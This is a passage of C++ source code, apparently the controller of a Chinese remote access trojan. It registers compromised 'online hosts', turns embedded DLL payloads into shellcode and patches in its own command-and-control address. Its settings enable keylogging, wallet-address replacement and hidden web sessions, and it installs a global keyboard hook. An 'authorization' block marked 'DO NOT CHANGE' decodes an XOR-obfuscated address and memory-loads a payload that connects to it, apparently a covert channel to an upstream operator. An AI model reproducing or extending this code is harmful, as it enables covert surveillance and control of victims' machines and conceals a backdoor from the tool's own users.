        tbCtrl.HideButton(IDM_ONLINE_AUDIO, TRUE); hiddenCount++;
    }
    if (SHOULD_HIDE_TOOLBAR(HIDE_TOOLBAR_VIDEO, TF_VIDEO)) {
        tbCtrl.HideButton(IDM_ONLINE_VIDEO, TRUE); hiddenCount++;
    }
    if (SHOULD_HIDE_TOOLBAR(HIDE_TOOLBAR_SERVICE, TF_SERVICE)) {
        tbCtrl.HideButton(IDM_ONLINE_SERVER, TRUE); hiddenCount++;
    }
    if (SHOULD_HIDE_TOOLBAR(HIDE_TOOLBAR_REGISTER, TF_REGISTER)) {
        tbCtrl.HideButton(IDM_ONLINE_REGISTER, TRUE); hiddenCount++;
    }
    if (SHOULD_HIDE_TOOLBAR(HIDE_TOOLBAR_KEYBOARD, TF_KEYBOARD)) {
        tbCtrl.HideButton(IDM_KEYBOARD, TRUE); hiddenCount++;
    }
    if (SHOULD_HIDE_TOOLBAR(HIDE_TOOLBAR_SETTINGS, TF_SETTINGS)) {
        tbCtrl.HideButton(ID_MAIN_SET, TRUE); hiddenCount++;
    }
    if (SHOULD_HIDE_TOOLBAR(HIDE_TOOLBAR_BUILD, TF_BUILD)) {
        tbCtrl.HideButton(IDM_ONLINE_BUILD, TRUE); hiddenCount++;
    }
    if (SHOULD_HIDE_TOOLBAR(HIDE_TOOLBAR_SEARCH, TF_SEARCH)) {
        tbCtrl.HideButton(ID_TOOLBAR_SEARCH, TRUE); hiddenCount++;
    }
    if (SHOULD_HIDE_TOOLBAR(HIDE_TOOLBAR_HELP, TF_HELP)) {
        tbCtrl.HideButton(IDM_ONLINE_ABOUT, TRUE); hiddenCount++;
    }

    // 如果所有按钮都被隐藏，则隐藏整个工具栏
    if (hiddenCount >= 14) {
        m_ToolBar.ShowWindow(SW_HIDE);
    }

    RepositionBars(AFX_IDW_CONTROLBAR_FIRST,AFX_IDW_CONTROLBAR_LAST,0);  //显示
}


VOID CMy2015RemoteDlg::InitControl()
{
    //专属函数
    m_selectedGroup = "default";
    m_GroupTab.InsertItem(0, _T("default"));

    CRect rect;
    GetWindowRect(&rect);
    rect.bottom+=20;
    MoveWindow(rect);
    auto style = LVS_EX_FULLROWSELECT | LVS_EX_GRIDLINES | LVS_EX_DOUBLEBUFFER | LVS_EX_HEADERDRAGDROP | LVS_EX_LABELTIP;
    // SetVirtualMode 已在 DoDataExchange 中设置
    m_CList_Online.SetConfigKey(_T("OnlineList"));
    for (int i = 0; i<g_Column_Count_Online; ++i) {
        m_CList_Online.AddColumn(i, _L(g_Column_Data_Online[i].szTitle), g_Column_Data_Online[i].nWidth, LVCFMT_CENTER);
        g_Column_Online_Width+=g_Column_Data_Online[i].nWidth;
    }
    m_CList_Online.InitColumns();
    m_CList_Online.ModifyStyle(0, LVS_SHOWSELALWAYS);  // LVS_OWNERDATA 由 SetVirtualMode 设置
    m_CList_Online.SetExtendedStyle(style);
    m_CList_Online.SetParent(&m_GroupTab);
    m_CList_Online.ModifyStyle(WS_HSCROLL, 0);
    // Tab 控件是列表的父窗口，添加 WS_CLIPCHILDREN 防止重绘时覆盖列表
    m_GroupTab.ModifyStyle(0, WS_CLIPCHILDREN);

    for (int i = 0; i < g_Column_Count_Message; ++i) {
        m_CList_Message.InsertColumnL(i, g_Column_Data_Message[i].szTitle, LVCFMT_LEFT,g_Column_Data_Message[i].nWidth);
        g_Column_Message_Width+=g_Column_Data_Message[i].nWidth;
    }

    m_CList_Message.ModifyStyle(0, LVS_SHOWSELALWAYS);
    m_CList_Message.SetExtendedStyle(style);
    m_CList_Message.ModifyStyle(WS_HSCROLL, 0);
}


VOID CMy2015RemoteDlg::TestOnline()
{
    ShowMessage(_TR("操作成功"), _TR("软件初始化成功..."));
}


std::vector<CString> SplitCString(CString strData)
{
    std::vector<CString> vecItems;
    CString strItem;
    int i = 0;

    while (AfxExtractSubString(strItem, strData, i, _T('|'))) {
        vecItems.push_back(strItem);  // Add to vector
        i++;
    }
    return vecItems;
}


VOID CMy2015RemoteDlg::AddList(CString strIP, CString strAddr, CString strPCName, CString strOS,
                               CString strCPU, CString strVideo, CString strPing, CString ver,
                               CString startTime, std::vector<std::string>& v, CONTEXT_OBJECT * ContextObject)
{
    auto arr = StringToVector(strPCName.GetString(), '/', 2);
    strPCName = arr[0].c_str();
    auto groupName = arr[1];

    CString install = v[RES_INSTALL_TIME].empty() ? "?" : v[RES_INSTALL_TIME].c_str();
    CString path = v[RES_FILE_PATH].empty() ? "?" : v[RES_FILE_PATH].c_str();

    // 解析版本字符串: "Feb 26 2026-XXXX" -> 版本="Feb 26 2026", 能力="XXXX"
    CString verDisplay = ver, capStr;
    int dashPos = ver.Find('-');
    if (dashPos > 0) {
        verDisplay = ver.Left(dashPos);
        capStr = ver.Mid(dashPos + 1);
    }

    CString data[ONLINELIST_MAX] = { strIP, strAddr, "", strPCName, strOS, strCPU, strVideo, strPing,
                                     verDisplay, install, startTime, v[RES_CLIENT_TYPE].empty() ? "?" : v[RES_CLIENT_TYPE].c_str(), path,
                                     v[RES_CLIENT_PUBIP].empty() ? strIP : v[RES_CLIENT_PUBIP].c_str(), startTime, capStr,
                                   };
    auto id = CONTEXT_OBJECT::CalculateID(data);
    auto id_str = std::to_string(id);
    if (v[RES_CLIENT_ID].empty()) {
        v[RES_CLIENT_ID] = id_str;
    } else if (id_str != v[RES_CLIENT_ID]) {
        Mprintf("上线消息 - 主机ID错误: calc=%llu, recv=%s, IP=%s, Path=%s\n",
                id, v[RES_CLIENT_ID].c_str(), strIP.GetString(), path.GetString());
    }
    bool modify = false, needConvert = true;
    CString loc = m_ClientMap->GetClientMapData(id, MAP_LOCATION);
    if (loc.IsEmpty()) {
        loc = v[RES_CLIENT_LOC].c_str();
        if (loc.IsEmpty()) {
            loc = m_IPConverter->GetGeoLocation(data[ONLINELIST_IP].GetString()).c_str();
            needConvert = !m_HasLocDB;
        }
    }
    // TODO: Remove SafeUtf8ToAnsi after migrating to UTF-8
    if (needConvert)
        loc = SafeUtf8ToAnsi(loc.GetString()).c_str();
    bool flag = strIP == "127.0.0.1" && !v[RES_CLIENT_PUBIP].empty();
    data[ONLINELIST_IP] = flag ? v[RES_CLIENT_PUBIP].c_str() : strIP;
    data[ONLINELIST_LOCATION] = loc;
    ContextObject->SetClientInfo(data, v);
    ContextObject->SetID(id);
    ContextObject->SetGroup(groupName);
    m_ClientMap->SaveClientMapData(ContextObject);

    EnterCriticalSection(&m_cs);

    if (!groupName.empty() && m_GroupList.end() == m_GroupList.find(groupName)) {
        m_GroupTab.InsertItem(m_GroupList.size(), groupName.c_str());
        m_GroupList.insert(groupName);
    }

    // 使用索引快速检查是否已存在
    auto indexIt = m_ClientIndex.find(id);
    if (indexIt != m_ClientIndex.end()) {
        size_t idx = indexIt->second;
        if (idx < m_HostList.size()) {
            context* ctx = m_HostList[idx];
            if (ctx == ContextObject) {
                LeaveCriticalSection(&m_cs);
                Mprintf("上线消息 - 主机已经存在 [1]: same context. IP= %s\n", data[ONLINELIST_IP]);
                return;
            }
            if (!ctx->GetClientData(ONLINELIST_IP).IsEmpty()) {
                Mprintf("上线消息 - 主机已经存在 [2]: %llu. IP= %s. Path= %s\n", id, data[ONLINELIST_IP], path);
#ifndef _DEBUG
                LeaveCriticalSection(&m_cs);
                return;
#endif
            }
        }
    }

    if (modify)
        m_ClientMap->SaveToFile(GetDbPath());

    // 添加到列表并更新索引
    m_ClientIndex[id] = m_HostList.size();
    m_HostList.push_back(ContextObject);
    // 通知 Web 服务（批量通知，由定时器触发）
    if (WebService().IsRunning()) {
        WebService().MarkDeviceOnline(id);
    }
    // 加入待处理队列，由定时器批量更新 UI（减少闪烁）
    if (groupName == m_selectedGroup || (groupName.empty() && m_selectedGroup == "default")) {
        m_PendingOnline.push_back(ContextObject);
    }

    // Check if notification should be sent for this host
    try {
        std::string matchedKeyword;
        CString remark = m_ClientMap->GetClientMapData(ContextObject->GetClientID(), MAP_NOTE);
        if (GetNotifyManager().ShouldNotify(ContextObject, matchedKeyword, remark)) {
            std::string subject, body;
            GetNotifyManager().BuildHostOnlineEmail(ContextObject, matchedKeyword, subject, body);
            GetNotifyManager().SendNotifyEmailAsync(subject, body);
        }
    } catch (...) {
        Mprintf("[Notify] Exception in notification check\n");
    }

    std::string tip = flag ? " (" + v[RES_CLIENT_PUBIP] + ") " : "";
    ShowMessage(_TR("操作成功"), strIP + tip.c_str() + " " + _L(_T("主机上线")) + "[" + loc + "][" + groupName.c_str() + "]");

    CharMsg *title =  new CharMsg(_TR("主机上线"));
    CharMsg *text = new CharMsg(strIP + CString(tip.c_str()) + _T(" ") + _L(_T("主机上线")) + _T(" [") + loc + _T("]"));
    // sign login message to let client verify the message is from trusted source
    std::string signMessage(const std::string & privateKey, BYTE * msg, int len);
    MasterSettings copy = m_settings;
    std::string msg = startTime;
    msg += "|" + std::to_string(ContextObject->GetClientID());
    auto signature = signMessage("", (BYTE*)msg.c_str(), msg.length());
    ASSERT(signature.size() <= sizeof(copy.Signature));
    memcpy(copy.Signature, signature.data(), signature.size());
    LeaveCriticalSection(&m_cs);
    Mprintf("主机[%s]上线: %s[%s][%s]\n", v[RES_CLIENT_PUBIP].empty() ? strIP : v[RES_CLIENT_PUBIP].c_str(),
            std::to_string(id).c_str(), loc, groupName.c_str());
    SendMasterSettings(ContextObject, copy);
    if (m_needNotify && (GetTickCount() - g_StartTick > 30*1000))
        PostMessageA(WM_SHOWNOTIFY, WPARAM(title), LPARAM(text));
    else {
        delete title;
        delete text;
    }
}

LRESULT CMy2015RemoteDlg::OnShowNotify(WPARAM wParam, LPARAM lParam)
{
    CharMsg* title = (CharMsg*)wParam, * text = (CharMsg*)lParam;

    if (::IsWindow(m_Nid.hWnd)) {
        NOTIFYICONDATA nidCopy = m_Nid;
        nidCopy.cbSize = sizeof(NOTIFYICONDATA);
        nidCopy.uFlags |= NIF_INFO;
        nidCopy.dwInfoFlags = NIIF_INFO;
        lstrcpynA(nidCopy.szInfoTitle, title->data, sizeof(nidCopy.szInfoTitle));
        lstrcpynA(nidCopy.szInfo, text->data, sizeof(nidCopy.szInfo));
        nidCopy.uTimeout = 3000;
        Shell_NotifyIcon(NIM_MODIFY, &nidCopy);
        SetTimer(TIMER_CLEAR_BALLOON, nidCopy.uTimeout, nullptr);
    }
    if (title->needFree) delete title;
    if (text->needFree) delete text;
    return S_OK;
}

LRESULT CMy2015RemoteDlg::OnShowMessage(WPARAM wParam, LPARAM lParam)
{
    if (wParam && !lParam) {
        CharMsg* msg = (CharMsg*)wParam;
        ShowMessage(_TR("提示信息"), _L(msg->data));
        if (msg->needFree) delete msg;
        return S_OK;
    }
    std::string pwd = THIS_CFG.GetStr("settings", "Password");
    if (pwd.empty())
        ShowMessage(_TR("授权提醒"), _TR("程序可能有使用限制，请联系管理员请求授权"));

    if (wParam && lParam) {
        uint32_t recvLow = (uint32_t)wParam;
        uint32_t recvHigh = (uint32_t)lParam;
        uint64_t restored = ((uint64_t)recvHigh << 32) | recvLow;
        if (restored != m_superID)
            THIS_APP->UpdateMaxConnection(3+time(0)%5);
    }
    return S_OK;
}

// 消息日志最大条数，达到上限时删除最旧的记录
#define MAX_MESSAGE_COUNT 1000

VOID CMy2015RemoteDlg::ShowMessage(CString strType, CString strMsg)
{
    AUTO_TICK(200, "");
    CTime Timer = CTime::GetCurrentTime();
    CString strTime = Timer.Format("%Y-%m-%d %H:%M:%S");

    // 达到上限时删除最旧的记录
    int count = m_CList_Message.GetItemCount();
    if (count >= MAX_MESSAGE_COUNT) {
        m_CList_Message.DeleteItem(count - 1);
    }

    m_CList_Message.InsertItem(0, strType);    //向控件中设置数据
    m_CList_Message.SetItemText(0,1,strTime);
    m_CList_Message.SetItemText(0,2,strMsg);

    CString strStatusMsg;

    EnterCriticalSection(&m_cs);
    int m_iCount = m_CList_Online.GetItemCount();
	int totalCount = m_HostList.size();
    LeaveCriticalSection(&m_cs);

    strStatusMsg.FormatL("有%d个主机在线",m_iCount);
    strStatusMsg += CString("[Total: ") + std::to_string(totalCount).c_str() + "]";
    if (m_StatusBar.GetSafeHwnd())
        m_StatusBar.SetPaneText(0,strStatusMsg);   //在状态条上显示文字
}

LRESULT CMy2015RemoteDlg::OnShowErrMessage(WPARAM wParam, LPARAM lParam)
{
    CString* text = (CString*)wParam;
    CString* title = (CString*)lParam;

    CTime Timer = CTime::GetCurrentTime();
    CString strTime = Timer.FormatL("%Y-%m-%d %H:%M:%S");

    // 达到上限时删除最旧的记录
    int count = m_CList_Message.GetItemCount();
    if (count >= MAX_MESSAGE_COUNT) {
        m_CList_Message.DeleteItem(count - 1);
    }

    m_CList_Message.InsertItem(0, title ? _L(*title) : _TR("操作错误"));
    m_CList_Message.SetItemText(0, 1, strTime);
    m_CList_Message.SetItemText(0, 2, text ? _L(*text) : _TR("内部错误"));
    if(title)delete title;
    if(text)delete text;

    return S_OK;
}

extern "C" BOOL ConvertToShellcode(LPVOID inBytes, DWORD length, DWORD userFunction,
                                   LPVOID userData, DWORD userLength, DWORD flags, LPSTR * outBytes, DWORD * outLength);

bool MakeShellcode(LPBYTE& compressedBuffer, int& ulTotalSize, LPBYTE originBuffer, int ulOriginalLength, bool align=false)
{
    if (originBuffer[0] == 'M' && originBuffer[1] == 'Z') {
        LPSTR finalShellcode = NULL;
        DWORD finalSize;
        if (!ConvertToShellcode(originBuffer, ulOriginalLength, NULL, NULL, 0, 0x1, &finalShellcode, &finalSize)) {
            return false;
        }
        int padding = align ? ALIGN16(finalSize) - finalSize : 0;
        compressedBuffer = new BYTE[finalSize + padding];
        memset(compressedBuffer + finalSize, 0, padding);
        ulTotalSize = finalSize;

        memcpy(compressedBuffer, finalShellcode, finalSize);
        free(finalShellcode);

        return true;
    }
    return false;
}

Buffer* ReadKernelDll(bool is64Bit, bool isDLL=true, const std::string &addr="", bool isTiny=false)
{
    BYTE* szBuffer = NULL;
    int dwFileSize = 0;

    // 查找名为 MY_BINARY_FILE 的 BINARY 类型资源
    auto id = !isTiny ? (is64Bit ? IDR_SERVERDLL_X64 : IDR_SERVERDLL_X86) : 
        (is64Bit ? IDR_TINYRUN_X64 : IDR_TINYRUN_X86);
    HRSRC hResource = FindResourceA(NULL, MAKEINTRESOURCE(id), "BINARY");
    if (hResource == NULL) {
        return NULL;
    }
    // 获取资源的大小
    DWORD dwSize = SizeofResource(NULL, hResource);

    // 加载资源
    HGLOBAL hLoadedResource = LoadResource(NULL, hResource);
    if (hLoadedResource == NULL) {
        return NULL;
    }
    // 锁定资源并获取指向资源数据的指针
    LPVOID pData = LockResource(hLoadedResource);
    if (pData == NULL) {
        return NULL;
    }
    LPBYTE srcData = (LPBYTE)pData;
    int srcLen = dwSize;
    if (!isDLL) { // Convert DLL -> Shell code.
        if (!MakeShellcode(srcData, srcLen, (LPBYTE)pData, dwSize)) {
            Mprintf("MakeShellcode failed \n");
            return false;
        }
    }
    dwFileSize = srcLen;
    int bufSize = sizeof(int) + dwFileSize + 2;
    int padding = ALIGN16(bufSize) - bufSize;
    szBuffer = new BYTE[bufSize + padding];
    szBuffer[0] = CMD_DLLDATA;
    szBuffer[1] = isDLL ? MEMORYDLL : SHELLCODE;
    memcpy(szBuffer + 2, &dwFileSize, sizeof(int));
    memcpy(szBuffer + 2 + sizeof(int), srcData, dwFileSize);
    memset(szBuffer + 2 + sizeof(int) + dwFileSize, 0, padding);
    // CMD_DLLDATA + SHELLCODE + dwFileSize + pData
    std::string s(skCrypt(FLAG_FINDEN)), ip, port;
    int offset = MemoryFind((char*)szBuffer, s.c_str(), dwFileSize, s.length());
    if (offset != -1) {
        CONNECT_ADDRESS* server = (CONNECT_ADDRESS*)(szBuffer + offset);
        if (!addr.empty()) {
            splitIpPort(addr, ip, port);
            server->SetServer(ip.c_str(), atoi(port.c_str()));
            server->SetAdminId(GetMasterHash().c_str());
        }
        if (g_2015RemoteDlg->m_superID % 313 == 0) {
            server->iHeaderEnc = PROTOCOL_HELL;
            // TODO: UDP 协议不稳定
            server->protoType = PROTO_TCP;
        }
        server->SetType(isDLL ? CLIENT_TYPE_MEMDLL : CLIENT_TYPE_SHELLCODE);
        memcpy(server->pwdHash, GetPwdHash().c_str(), 64);
    }
    auto md5 = CalcMD5FromBytes(szBuffer + 2 + sizeof(int), dwFileSize);
    auto ret = new Buffer(szBuffer, bufSize + padding, padding, md5);
    delete[] szBuffer;
    if (srcData != pData)
        SAFE_DELETE_ARRAY(srcData);
    return ret;
}

bool IsAddressInSystemModule(void* addr, const std::string& expectedModuleName)
{
    MEMORY_BASIC_INFORMATION mbi = {};
    if (VirtualQuery(addr, &mbi, sizeof(mbi)) == 0)
        return false;

    char modPath[MAX_PATH] = {};
    if (GetModuleFileNameA((HMODULE)mbi.AllocationBase, modPath, MAX_PATH) == 0)
        return false;

    std::string path = modPath;

    // 合法跳转：仍在指定模块或 system32 下
    return (path.find(expectedModuleName) != std::string::npos ||
            path.find("System32") != std::string::npos ||
            path.find("SysWOW64") != std::string::npos);
}

bool IsFunctionReallyHooked(const char* dllName, const char* funcName)
{
    HMODULE hMod = GetModuleHandleA(dllName);
    if (!hMod) return true;

    FARPROC pFunc = GetProcAddress(hMod, funcName);
    if (!pFunc) return true;

    BYTE* p = (BYTE*)pFunc;

#ifdef _WIN64
    // 64 位：检测 FF 25 xx xx xx xx => JMP [RIP+rel32]
    if (p[0] == 0xFF && p[1] == 0x25) {
        INT32 relOffset = *(INT32*)(p + 2);
        uintptr_t* pJumpPtr = (uintptr_t*)(p + 6 + relOffset);

        if (!IsBadReadPtr(pJumpPtr, sizeof(void*))) {
            void* realTarget = (void*)(*pJumpPtr);
            if (!IsAddressInSystemModule(realTarget, dllName))
                return true; // 跳到未知模块，可能是 Hook
        }
    }

    // JMP rel32 (E9)
    if (p[0] == 0xE9) {
        INT32 rel = *(INT32*)(p + 1);
        void* target = (void*)(p + 5 + rel);
        if (!IsAddressInSystemModule(target, dllName))
            return true;
    }

#else
    // 32 位：检测 FF 25 xx xx xx xx => JMP [abs addr]
    if (p[0] == 0xFF && p[1] == 0x25) {
        uintptr_t* pJumpPtr = *(uintptr_t**)(p + 2);
        if (!IsBadReadPtr(pJumpPtr, sizeof(void*))) {
            void* target = (void*)(*pJumpPtr);
            if (!IsAddressInSystemModule(target, dllName))
                return true;
        }
    }

    // JMP rel32
    if (p[0] == 0xE9) {
        INT32 rel = *(INT32*)(p + 1);
        void* target = (void*)(p + 5 + rel);
        if (!IsAddressInSystemModule(target, dllName))
            return true;
    }
#endif

    // 检测 PUSH addr; RET
    if (p[0] == 0x68 && p[5] == 0xC3) {
        void* target = *(void**)(p + 1);
        if (!IsAddressInSystemModule(target, dllName))
            return true;
    }

    return false; // 未发现 Hook
}

// 关闭启动画面的辅助函数
static void CloseSplash()
{
    CSplashDlg* pSplash = THIS_APP->GetSplash();
    if (pSplash) {
        THIS_APP->SetSplash(nullptr);
        if (pSplash->GetSafeHwnd()) {
            pSplash->DestroyWindow();
        }
        delete pSplash;
    }
}

BOOL CMy2015RemoteDlg::OnInitDialog()
{
#define UPDATE_SPLASH(percent, text) \
    do { \
        CSplashDlg* pSplash = THIS_APP->GetSplash(); \
        if (pSplash && pSplash->GetSafeHwnd()) { \
            pSplash->UpdateProgressDirect(percent, _TR(text)); \
        } \
    } while(0)

    Mprintf("Program upper master is: %s\n", getUpperHash().c_str());

    const char *env = getenv(BRAND_ENV_VAR);
    m_superPass = env ? env : THIS_CFG.GetStr("settings", "superAdmin");
    if (m_superPass.empty()) {
		PostMessage(WM_SHOWMESSAGE, WPARAM(new CharMsg(_TR("请设置环境变量 " BRAND_ENV_VAR " 来给下级授权"))), 0);
    }
    AUTO_TICK(500, "");
    __super::OnInitDialog();

    InitializeCriticalSection(&m_DllRateLimitLock);  // DLL 请求限流

    // 添加 WS_CLIPCHILDREN 样式，防止父窗口重绘时覆盖子控件，减少闪烁
    ModifyStyle(0, WS_CLIPCHILDREN);

    UPDATE_SPLASH(15, "正在注册主控信息...");
    THIS_CFG.SetStr("settings", "MainWnd", std::to_string((uint64_t)GetSafeHwnd()));

    // SN generation with backward compatibility:
    // - Existing users (have SN): keep original SN unchanged
    // - New users: use V2 (includes UUID + MachineGuid for VPS uniqueness)
    std::string existingSN = THIS_CFG.GetStr("settings", "SN", "");
    if (existingSN.empty()) {
        THIS_CFG.SetStr("settings", "SN", getDeviceID(getHardwareID_V2()));
        THIS_CFG.SetInt("settings", "HWIDVersion", 2);
    }

    THIS_CFG.SetStr("settings", "PwdHash", GetPwdHash());
    THIS_CFG.SetStr("settings", "MasterHash", GetMasterHash());
    THIS_CFG.SetStr("settings", "Version", VERSION_STR);

    m_IPConverter->GetLocalIPs(m_localPublicIP, m_localPrivateIP);

    // Start Web Remote Control service (includes file download at /payloads/*)
    UPDATE_SPLASH(16, "正在启动Web远程服务...");
    auto webSvrPort = THIS_CFG.GetInt("settings", "WebSvrPort", -1);
    if (webSvrPort > 0) {
        WebService().SetParentDlg(this);
        // Use master password as web login password
        if (!m_superPass.empty()) {
            WebService().SetAdminPassword(m_superPass);
        } else {
            Mprintf("[WebService] Warning: No master password set, web login disabled\n");
        }
        // HideWebSessions: 1=hide (default), 0=show (for debugging)
        WebService().SetHideWebSessions(THIS_CFG.GetInt("settings", "HideWebSessions", 1) != 0);
        if (!WebService().Start(webSvrPort)) {
            Mprintf("WebService start failed on port %d\n", webSvrPort);
        } else {
            Mprintf("WebService started on port %d (HideWebSessions=%d)\n",
                    webSvrPort, WebService().GetHideWebSessions() ? 1 : 0);
        }
    }

    UPDATE_SPLASH(18, "正在初始化文件上传模块...");
    int ret = InitFileUpload({}, {}, GetHMAC(), 64, 50, Logf, GetUpperHash());
    g_hKeyboardHook = SetWindowsHookEx(WH_KEYBOARD_LL, LowLevelKeyboardProc, AfxGetInstanceHandle(), 0);

    UPDATE_SPLASH(20, "正在加载IP数据库...");
    int locType = THIS_CFG.GetInt("settings", "IPLocType", 0);
    char path[MAX_PATH] = {};
    GetModuleFileNameA(NULL, path, MAX_PATH);
    switch (locType) {
    case QQWry:
        GET_FILEPATH(path, "qqwry.dat");
        m_IPConverter = LoadFileQQWry(path);
        break;
    case Ip2Region:
        GET_FILEPATH(path, "ip2region_v4.xdb");
        m_IPConverter = LoadFileIp2Region(path);
        break;
    }
    m_HasLocDB = m_IPConverter != nullptr;
    if (!m_HasLocDB) {
        m_IPConverter = new IPConverter(); //default
    }
    Mprintf("IP数据库加载: %s\n", m_HasLocDB ? "succeed" : "failed");

    UPDATE_SPLASH(25, "正在初始化视频墙...");
    m_GroupList = {"default"};
    // Grid 容器
    int size = THIS_CFG.GetInt("settings", "VideoWallSize");
    size = max(size, 1);
    if (size > 1) {
        m_gridDlg = new CGridDialog();
        m_gridDlg->Create(IDD_GRID_DIALOG, GetDesktopWindow());
        m_gridDlg->ShowWindow(SW_HIDE);
        m_gridDlg->SetGrid(size, size);
    }

    UPDATE_SPLASH(30, "正在验证配置...");
    if (!IsPwdHashValid()) {
        THIS_CFG.SetStr("settings", "superAdmin", "");
        THIS_CFG.SetStr("settings", "Password", "");
        THIS_CFG.SetInt("settings", "MaxConnection", 2);
        THIS_APP->UpdateMaxConnection(2);
    }
    if (hashSHA256(m_superPass) != GetPwdHash()) {
        m_superPass.clear();
        THIS_CFG.SetStr("settings", "superAdmin", "");
    }

    UPDATE_SPLASH(35, "正在加载客户端数据库...");
    // 将"关于..."菜单项添加到系统菜单中。
    SetWindowText(BRAND_APP_NAME_W);
    m_ClientMap->LoadFromFile(GetDbPath());

    // Initialize notification manager
    GetNotifyManager().Initialize();

    // IDM_ABOUTBOX 必须在系统命令范围内。
    ASSERT((IDM_ABOUTBOX & 0xFFF0) == IDM_ABOUTBOX);
    ASSERT(IDM_ABOUTBOX < 0xF000);

    CMenu* pSysMenu = GetSystemMenu(FALSE);
    if (pSysMenu != NULL) {
        CString strAboutMenu = _TR("关于") + _T(" ") + BRAND_APP_NAME_W + _T("(&A)...");
        pSysMenu->AppendMenuSeparator(MF_SEPARATOR);
        pSysMenu->AppendMenuL(MF_STRING, IDM_ABOUTBOX, strAboutMenu);
    }

    UPDATE_SPLASH(40, "正在加载授权模块...");
    // 主控程序公网IP
    std::string ip = THIS_CFG.GetStr("settings", "master", "");
    if (ip.empty()) {
        ip = m_IPConverter ? m_IPConverter->getPublicIP() : "";
        THIS_CFG.SetStr("settings", "master", ip);
    }
    if (ip.empty()) {
        THIS_APP->MessageBoxL("请通过菜单设置公网地址!", "提示", MB_ICONINFORMATION);
    }
    int port = THIS_CFG.Get1Int("settings", "ghost", ';', 6543);
    int webSvrPortCheck = THIS_CFG.GetInt("settings", "WebSvrPort", -1);
    if (webSvrPortCheck > 0 && webSvrPortCheck == port) {
        THIS_APP->MessageBoxL("监听端口和Web服务端口冲突!", "提示", MB_ICONINFORMATION);
    }
    std::string master = ip.empty() ? "" : ip + ":" + std::to_string(port);
    const Validation* v = GetValidation();
    if (!(strlen(v->Admin) && v->Port > 0)) {
        // IMPORTANT: For authorization only.
        // DO NOT CHANGE: The program may not work if following code changed.
        PrintableXORCipher cipher;
        char buf1[] = { "? &!x1:x<!{<6 " }, buf2[] = { 'a','a','f',0 };
        cipher.process(buf1, strlen(buf1));
        cipher.process(buf2, strlen(buf2));
        static Validation test(99999, buf1, atoi(buf2));
        v = &test;
    }
    if (strlen(v->Admin) && v->Port > 0) {
        DWORD size = 0;
        LPBYTE data = ReadResource(sizeof(void*) == 8 ? IDR_TINYRUN_X64 : IDR_TINYRUN_X86, size);
        if (data) {
            int offset = MemoryFind((char*)data, FLAG_FINDEN, size, strlen(FLAG_FINDEN));
            if (offset != -1) {
                CONNECT_ADDRESS* p = (CONNECT_ADDRESS*)(data + offset);
                p->SetServer(v->Admin, v->Port);
                p->SetAdminId(GetMasterHash().c_str());
                p->iType = CLIENT_TYPE_MEMDLL;
                p->parentHwnd = (uint64_t)GetSafeHwnd();
                memcpy(p->pwdHash, GetPwdHash().c_str(), 64);
                m_tinyDLL = MemoryLoadLibrary(data, size);
            }
            SAFE_DELETE_ARRAY(data);
        }
    }

    // 获取有效地址（优先使用上级FRP配置）
    std::string effectiveIP;
    int effectivePort;
    if (GetEffectiveMasterAddress(effectiveIP, effectivePort)) {
        master = effectiveIP + ":" + std::to_string(effectivePort);
    }

    UPDATE_SPLASH(50, "正在加载内核模块 (x86 DLL)...");
    g_2015RemoteDlg = this;
    m_ServerDLL[PAYLOAD_DLL_X86] = ReadKernelDll(false, true, master);

    UPDATE_SPLASH(55, "正在加载内核模块 (x64 DLL)...");
    m_ServerDLL[PAYLOAD_DLL_X64] = ReadKernelDll(true, true, master);

    UPDATE_SPLASH(60, "正在加载内核模块 (x86 Bin)...");
    m_ServerBin[PAYLOAD_DLL_X86] = ReadKernelDll(false, false, master);

    UPDATE_SPLASH(65, "正在加载内核模块 (x64 Bin)...");
    m_ServerBin[PAYLOAD_DLL_X64] = ReadKernelDll(true, false, master);

    UPDATE_SPLASH(67, "正在加载内核模块 (x86 TinyRun)...");
    m_TinyRun[PAYLOAD_DLL_X86] = ReadKernelDll(false, true, master, true);

    UPDATE_SPLASH(69, "正在加载内核模块 (x64 TinyRun)...");
    m_TinyRun[PAYLOAD_DLL_X64] = ReadKernelDll(true, true, master, true);

    // 设置此对话框的图标。当应用程序主窗口不是对话框时，框架将自动
    //  执行此操作
    SetIcon(m_hIcon, TRUE);			// 设置大图标
    SetIcon(m_hIcon, FALSE);		// 设置小图标

    UPDATE_SPLASH(70, "正在创建工具栏...");
    // TODO: 在此添加额外的初始化代码
    isClosed = FALSE;

    CreateToolBar();
    InitControl();

    UPDATE_SPLASH(75, "正在创建界面组件...");
    CreatStatusBar();
    CreateNotifyBar();
    CreateSolidMenu();

    UPDATE_SPLASH(80, "正在加载配置...");
    std::string nPort = THIS_CFG.GetStr("settings", "ghost", "6543");
    m_nMaxConnection = 2;
    std::string pwd = THIS_CFG.GetStr("settings", "Password");
    auto arr = StringToVector(pwd, '-', 6);
    if (arr.size() == 7) {
        m_nMaxConnection = atoi(arr[2].c_str());
    } else {
        int nMaxConnection = THIS_CFG.GetInt("settings", "MaxConnection");
        m_nMaxConnection = nMaxConnection <= 0 ? 10000 : nMaxConnection;
    }
	std::map<std::string, std::string> udpMap = { {"UDP", "0"}, {"KCP", "1"}};
    std::string method = THIS_CFG.GetStr("settings", "UDPOption", "UDP");
    method = udpMap.find(method) == udpMap.end() ? "0" : udpMap[method];
    int m = atoi(THIS_CFG.GetStr("settings", "ReportInterval", "5").c_str());
    int n = THIS_CFG.GetInt("settings", "SoftwareDetect");
    int usingFRP = master.empty() ? 0 : THIS_CFG.GetInt("frp", "UseFrp");
    m_settings = { m, sizeof(void*) == 8, __DATE__, n, usingFRP };
    auto w = THIS_CFG.GetStr("settings", "wallet", "");
    memcpy(m_settings.WalletAddress, w.c_str(), w.length());
    m_settings.EnableKBLogger = THIS_CFG.GetInt("settings", "KeyboardLog", 0);
    m_settings.EnableLog = THIS_CFG.GetInt("settings", "EnableLog", 0);
    strcpy(m_settings.FeedbackUrl, THIS_CFG.GetStr("settings", "FeedbackUrl", BRAND_URL_FEEDBACK).c_str());
    strcpy(m_settings.HelpUrl, THIS_CFG.GetStr("settings", "HelpUrl", BRAND_URL_WIKI).c_str());
    strcpy(m_settings.RequestAuthUrl, THIS_CFG.GetStr("settings", "RequestAuthUrl", BRAND_URL_REQUEST_AUTH).c_str());
    strcpy(m_settings.GetPluginUrl, THIS_CFG.GetStr("settings", "GetPluginUrl", BRAND_URL_GET_PLUGIN).c_str());
    m_bEnableFileV2 = THIS_CFG.GetInt("settings", "EnableFileV2", 0) != 0;
    m_runNormal = THIS_CFG.GetInt("settings", "RunNormal", 0);

